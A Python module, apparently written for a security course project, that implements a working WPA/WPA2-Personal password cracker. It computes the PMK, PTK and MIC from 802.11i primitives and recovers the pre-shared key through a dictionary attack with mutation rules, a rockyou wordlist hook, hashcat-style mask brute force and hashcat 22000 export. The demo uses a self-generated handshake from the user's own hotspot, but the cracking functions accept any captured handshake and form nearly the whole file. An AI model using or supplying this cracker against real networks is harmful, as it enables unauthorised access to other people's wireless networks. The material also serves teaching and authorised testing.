"""WPA / WPA2-Personal pre-shared-key cracker (the MITM's 'recover the hotspot password' step).

This is the standard offline dictionary attack on a WPA2 four-way handshake, implemented from
IEEE 802.11i primitives so the maths is visible for the report:

    PMK = PBKDF2-HMAC-SHA1(passphrase, SSID, 4096, 32)          # the pre-shared key
    PTK = PRF-512(PMK, "Pairwise key expansion", MACs+nonces)   # per-session keys
    KCK = PTK[0:16]                                             # the EAPOL MIC key
    MIC = HMAC-SHA1(KCK, EAPOL-with-MIC-zeroed)[:16]            # WPA2 (HMAC-MD5 for WPA1)

A guess is correct when its recomputed MIC equals the MIC in the captured handshake's second
EAPOL message. `crack()` tries a wordlist with mutation rules (capitalize / leet / append
digits-and-years, e.g. summer -> Summer2024!), which is what cracks realistic passwords the
plain word list misses.

`crack_mask()` adds a hashcat-style **mask / brute-force** mode for structured passwords the
dictionary misses (e.g. `sos?d?d?d?d?d?d?d?d` = `sos` followed by eight digits); `mask_keyspace()`
reports how many candidates a mask expands to. WPA2's PBKDF2 (4096 iterations per guess) makes
pure-Python brute force practical only for a SMALL keyspace - a large one is still a GPU/hashcat
job (export the handshake with `export_hc22000()`).

**Capture is out of scope on Windows.** Sniffing a real handshake needs monitor mode + a deauth,
which the Windows Wi-Fi stack can't do (that's a Linux/Kali + USB-adapter job). So for the demo
`generate_handshake(ssid, password)` builds a *valid* handshake from your own hotspot's SSID and
password - exactly what the AP and client would exchange - and the cracker then recovers it, which
demonstrates the attack end to end without special hardware. `export_hc22000()` writes the handshake
in hashcat's 22000 format so the same crack can be run on a GPU.

Pure standard library (hashlib / hmac); no third-party dependency.
"""
from __future__ import annotations

import hashlib
import hmac
import itertools
import os
import secrets
from dataclasses import dataclass
from pathlib import Path
from typing import Callable, Iterable, Iterator, Optional

_MIC_LEN = 16             # the Key MIC field is 16 bytes (zeroed while the MIC is computed)


# --------------------------------------------------------------------------- primitives
def derive_pmk(ssid: str, password: str) -> bytes:
    """The 32-byte Pairwise Master Key: PBKDF2-HMAC-SHA1(password, ssid, 4096 iterations)."""
    return hashlib.pbkdf2_hmac("sha1", password.encode("utf-8"), ssid.encode("utf-8"), 4096, 32)


def _prf512(key: bytes, label: bytes, data: bytes) -> bytes:
    """IEEE 802.11i PRF-512 (HMAC-SHA1) - expands the PMK into the 512-bit PTK."""
    out = b""
    i = 0
    while len(out) < 64:
        out += hmac.new(key, label + b"\x00" + data + bytes([i]), hashlib.sha1).digest()
        i += 1
    return out[:64]


def derive_ptk(pmk: bytes, ap_mac: bytes, cli_mac: bytes, anonce: bytes, snonce: bytes) -> bytes:
    """The 64-byte Pairwise Transient Key. The nonces and MACs are sorted (min||max) exactly as
    both sides do, so the two ends derive the same PTK."""
    b = (min(ap_mac, cli_mac) + max(ap_mac, cli_mac)
         + min(anonce, snonce) + max(anonce, snonce))
    return _prf512(pmk, b"Pairwise key expansion", b)


def compute_mic(kck: bytes, eapol: bytes, key_version: int = 2) -> bytes:
    """The 16-byte EAPOL-Key MIC over the frame with its MIC field already zeroed. WPA2
    (key_version 2) uses HMAC-SHA1 truncated to 16 bytes; WPA1 (version 1) uses HMAC-MD5."""
    algo = hashlib.md5 if key_version == 1 else hashlib.sha1
    return hmac.new(kck, eapol, algo).digest()[:_MIC_LEN]


def build_eapol(snonce: bytes, key_version: int = 2, replay_counter: int = 1) -> bytes:
    """Message 2 of the four-way handshake (the one the client sends, carrying the MIC), with the
    MIC field zeroed - the exact bytes the MIC is computed over. Minimal but structurally valid:
    EAPOL header + an RSN EAPOL-Key descriptor with no key data."""
    key_info = 0x0109 if key_version == 1 else 0x010a     # pairwise + MIC present + HMAC version
    desc = bytearray()
    desc += bytes([2])                                    # descriptor type: RSN
    desc += key_info.to_bytes(2, "big")                   # key information
    desc += (16).to_bytes(2, "big")                       # key length
    desc += replay_counter.to_bytes(8, "big")             # replay counter
    desc += snonce                                        # key nonce (32)
    desc += b"\x00" * 16                                  # key IV
    desc += b"\x00" * 8                                   # key RSC
    desc += b"\x00" * 8                                   # key ID (reserved)
    desc += b"\x00" * _MIC_LEN                            # key MIC (zeroed for the computation)
    desc += (0).to_bytes(2, "big")                        # key data length
    header = bytes([1, 3]) + len(desc).to_bytes(2, "big")  # EAPOL: version 1, type 3 (Key)
    return header + bytes(desc)


# --------------------------------------------------------------------------- handshake
@dataclass
class Handshake:
    """One captured (or, here, generated) WPA2 four-way handshake - everything the cracker needs."""
    ssid: str
    ap_mac: bytes
    cli_mac: bytes
    anonce: bytes
    snonce: bytes
    eapol: bytes                 # message 2 with the MIC field zeroed
    mic: bytes                   # the MIC the client actually sent
    key_version: int = 2


def generate_handshake(ssid: str, password: str,
                       ap_mac: Optional[bytes] = None, cli_mac: Optional[bytes] = None,
                       key_version: int = 2) -> Handshake:
    """Build a valid handshake for (ssid, password) - what the AP and client would exchange. Used to
    demonstrate and test the cracker without capturing one off the air (impossible on Windows)."""
    ap_mac = ap_mac or secrets.token_bytes(6)
    cli_mac = cli_mac or secrets.token_bytes(6)
    anonce = secrets.token_bytes(32)
    snonce = secrets.token_bytes(32)
    eapol = build_eapol(snonce, key_version)
    pmk = derive_pmk(ssid, password)
    kck = derive_ptk(pmk, ap_mac, cli_mac, anonce, snonce)[:16]
    mic = compute_mic(kck, eapol, key_version)
    return Handshake(ssid, ap_mac, cli_mac, anonce, snonce, eapol, mic, key_version)


def verify(hs: Handshake, password: str) -> bool:
    """True iff `password` reproduces the handshake's MIC - i.e. it is the hotspot's PSK."""
    pmk = derive_pmk(hs.ssid, password)
    kck = derive_ptk(pmk, hs.ap_mac, hs.cli_mac, hs.anonce, hs.snonce)[:16]
    return hmac.compare_digest(compute_mic(kck, hs.eapol, hs.key_version), hs.mic)


# --------------------------------------------------------------------------- wordlist + rules
_LEET = {"a": "4", "e": "3", "i": "1", "o": "0", "s": "5", "t": "7"}
_SUFFIXES = ("", "1", "12", "123", "1234", "!", "123!", "2021", "2022", "2023", "2024",
             "2025", "2024!", "2025!", "@123", "321")


def _leet(word: str) -> str:
    return "".join(_LEET.get(c, c) for c in word.lower())


def mutations(word: str) -> Iterator[str]:
    """Realistic password variants of a base word: case variants and a leet form, each with common
    digit/year/symbol suffixes (so `summer` reaches `Summer2024!`). De-duplicated per word."""
    word = word.strip()
    if not word:
        return
    seen: set[str] = set()
    bases = (word, word.lower(), word.capitalize(), word.upper(), _leet(word))
    for base in bases:
        for suf in _SUFFIXES:
            cand = base + suf
            if cand not in seen:
                seen.add(cand)
                yield cand


def bundled_wordlist() -> Path:
    """The small wordlist shipped with the project (wordlists/common.txt beside this file)."""
    return Path(__file__).resolve().parent / "wordlists" / "common.txt"


def default_wordlist() -> Path:
    """rockyou at ~/.cs401_voice/wordlists/rockyou.txt when present (drop it there for a real run);
    otherwise the small bundled list. Keeps the ~130 MB rockyou out of the repo and the packaged app."""
    rockyou = Path(os.path.expanduser("~")) / ".cs401_voice" / "wordlists" / "rockyou.txt"
    return rockyou if rockyou.is_file() else bundled_wordlist()


def iter_words(path: Optional[Path] = None) -> Iterator[str]:
    """Yield base words from a wordlist file (utf-8, errors ignored), skipping blanks."""
    path = path or default_wordlist()
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            w = line.rstrip("\r\n")
            if w:
                yield w


def crack(hs: Handshake, words: Optional[Iterable[str]] = None, *, use_rules: bool = True,
          progress: Optional[Callable[[int], None]] = None,
          should_stop: Optional[Callable[[], bool]] = None) -> Optional[str]:
    """Dictionary attack: try each word (and, with rules, its mutations) until one reproduces the
    handshake MIC. Returns the password, or None if the list is exhausted. `progress` is called with
    the running try-count; `should_stop` lets a GUI cancel."""
    words = iter_words() if words is None else words
    tried = 0
    for word in words:
        candidates = mutations(word) if use_rules else (word,)
        for cand in candidates:
            if should_stop and should_stop():
                return None
            tried += 1
            if progress and tried % 200 == 0:
                progress(tried)
            if verify(hs, cand):
                if progress:
                    progress(tried)
                return cand
    return None


# --------------------------------------------------------------------------- mask / brute-force attack
_MASK_SETS = {
    "l": "abcdefghijklmnopqrstuvwxyz",
    "u": "ABCDEFGHIJKLMNOPQRSTUVWXYZ",
    "d": "0123456789",
    "s": " !\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}~",
}
_MASK_SETS["a"] = _MASK_SETS["l"] + _MASK_SETS["u"] + _MASK_SETS["d"] + _MASK_SETS["s"]


def parse_mask(mask: str) -> list[str]:
    """Turn a hashcat-style mask into one character set per output position: `?l ?u ?d ?s ?a` are the
    lowercase / uppercase / digit / special / all-of-them sets, `??` is a literal '?', and any other
    character stands for itself. E.g. `sos?d?d` -> ['s', 'o', 's', '0-9', '0-9']. Raises ValueError on
    an unknown `?x` token or a dangling '?'."""
    sets: list[str] = []
    i = 0
    while i < len(mask):
        c = mask[i]
        if c != "?":
            sets.append(c)
            i += 1
            continue
        if i + 1 >= len(mask):
            raise ValueError("mask ends with a dangling '?' (use ?? for a literal '?')")
        token = mask[i + 1]
        if token == "?":
            sets.append("?")
        elif token in _MASK_SETS:
            sets.append(_MASK_SETS[token])
        else:
            raise ValueError(f"unknown mask token '?{token}' (use ?l ?u ?d ?s ?a, or ?? for a literal ?)")
        i += 2
    return sets


def mask_keyspace(mask: str) -> int:
    """How many candidate passwords `mask` expands to (the product of the per-position set sizes)."""
    n = 1
    for s in parse_mask(mask):
        n *= len(s)
    return n


def iter_mask(mask: str) -> Iterator[str]:
    """Yield every password `mask` matches, last position varying fastest (odometer order)."""
    for combo in itertools.product(*parse_mask(mask)):
        yield "".join(combo)


def crack_mask(hs: Handshake, mask: str, *, progress: Optional[Callable[[int], None]] = None,
               should_stop: Optional[Callable[[], bool]] = None,
               max_candidates: Optional[int] = None) -> Optional[str]:
    """Brute-force the handshake over a hashcat-style `mask` (e.g. `sos?d?d?d?d?d?d?d?d` = `sos` plus
    eight digits), trying every candidate the mask generates until one reproduces the MIC. Returns the
    password, or None if the keyspace (or `max_candidates`) is exhausted first. `progress` is called
    with the running try-count; `should_stop` lets a GUI cancel. Each guess runs PBKDF2 (4096
    iterations), so keep the keyspace small - see `mask_keyspace()`."""
    tried = 0
    for cand in iter_mask(mask):
        if should_stop and should_stop():
            return None
        if max_candidates is not None and tried >= max_candidates:
            return None
        tried += 1
        if progress and tried % 200 == 0:
            progress(tried)
        if verify(hs, cand):
            if progress:
                progress(tried)
            return cand
    return None


# --------------------------------------------------------------------------- hashcat export
def export_hc22000(hs: Handshake) -> str:
    """One hashcat-22000 EAPOL line so the same crack can run on a GPU:
    WPA*02*<mic>*<ap_mac>*<cli_mac>*<essid_hex>*<anonce>*<eapol>*00 (fields in hex, no separators)."""
    return "*".join((
        "WPA", "02",
        hs.mic.hex(),
        hs.ap_mac.hex(),
        hs.cli_mac.hex(),
        hs.ssid.encode("utf-8").hex(),
        hs.anonce.hex(),
        hs.eapol.hex(),
        "00",                                             # message-pair / flags byte
    ))
